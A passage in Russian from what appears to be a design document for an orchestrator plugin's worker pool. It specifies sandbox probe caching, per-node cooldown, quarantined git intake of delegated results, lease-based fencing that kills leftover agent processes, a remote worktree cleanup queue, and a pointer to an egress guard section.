   - Для каскадного отбора узла используется монотонный кэш `30–60 с` (`REMOTE_SANDBOX_PROBE_CACHE_TTL_MS = 45_000`, ключ `(hostId, sandboxBootId)`, мгновенная инвалидация при смене `sandbox_boot_id` или уходе в `cooldown`), а на допуске (`preSpawnGate` / `sandboxAdmission`) всегда выполняется живой preflight (`bypassCache: true`) без опоры на кэш.
   - Отказ удалённой пробы на одном внешнем узле переводит в `cooldown` (`reportNodeFailure`) **только этот узел**, **не** выставляет глобальное удержание `scope = "sandbox"` в `route_holds` и не блокирует выбор других узлов пула или локального сервера.
   - Принятые результаты распределённого `delegate` вытягиваются исключительно основным сервером в карантин `refs/bb-incoming/<taskKey>/a<N>` с `git -c transfer.fsckObjects=true`, квотой `bundleMaxBytes`, проверкой предковости/fast-forward и двухфазным CAS эпохи `a<N>` в SQLite `BEGIN IMMEDIATE` ([orchestrator-worker-pool.md §6](orchestrator-worker-pool.md)). Константа `ZERO_LEAK_SANDBOX_AVAILABLE` в `PLUG-486` остаётся `false` до реализации боевого транспорта `snapshot-sandbox` в ядре BB (§33.0).
4. **Ограждение процессов и отложенная уборка рабочих деревьев в Фазе 3Б (`PLUG-487`, r34.14, [ADR-0071](../adr/0071-orchestrator-monotonic-lease-and-remote-cleanup-queue.md), [orchestrator-worker-pool.md §7–§8](orchestrator-worker-pool.md)):**
   - При истечении монотонной аренды (`WORKER_LEASE_KILL_MS = 30_000` по `process.hrtime.bigint()` без продления `worker-pool.renewDelegationLease` [new]) либо по RPC `worker-pool.fenceDelegation` [new] хост-модуль (`plugins/bb-plugin-orchestrator/src/host.ts`) закрывает локальную эпоху `a<N>`, записывает маркер ограждения вне рабочего дерева Git и принудительно останавливает все процессы с рабочим каталогом внутри `<workspacePath>` через штатный экспорт SDK `experimental_killProcessesWithCwdUnder({ directories: [workspacePath], graceMs: 5_000 })` [new] (`SIGTERM` → `SIGKILL`), не оставляя «зомби»-процессов агента.
   - Перед удалением рабочего дерева внутри `worker-pool.cleanupDelegation` также выполняется `experimental_killProcessesWithCwdUnder` [new]; если воркер недоступен в момент завершения/отмены делегирования или закрытия задачи (`taskCleanup`), уборка гарантированно ставится в персистентную очередь `remote_cleanup_queue` [new] (`plugins/bb-plugin-orchestrator/src/store.ts`, дренаж в `plugins/bb-plugin-orchestrator/src/janitor.ts` строго при `!opts.dryRun && apply` и событийно по возвращении узла в `healthy`/`busy` с экспоненциальным backoff, очистка по `experimental_host.deleted` [new] в `plugins/bb-plugin-orchestrator/server.ts`), исключая накопление невычищенных рабочих деревьев и остаточных данных на внешних узлах.

## 8. Нетрастовый шлюз через привратника (`PLUG-648`, r34.16)

Для маршрутов `pi` под привратником песочница и DLP подключаются по [orchestrator.md §64](orchestrator.md), решение — [ADR-0109](../adr/0109-orchestrator-public-egress-guard.md) [new]. Там, где §64 расходится с этим документом, верен §64. Для остальных маршрутов `public` всё прежнее, `ZERO_LEAK_SANDBOX_AVAILABLE` остаётся `false`.
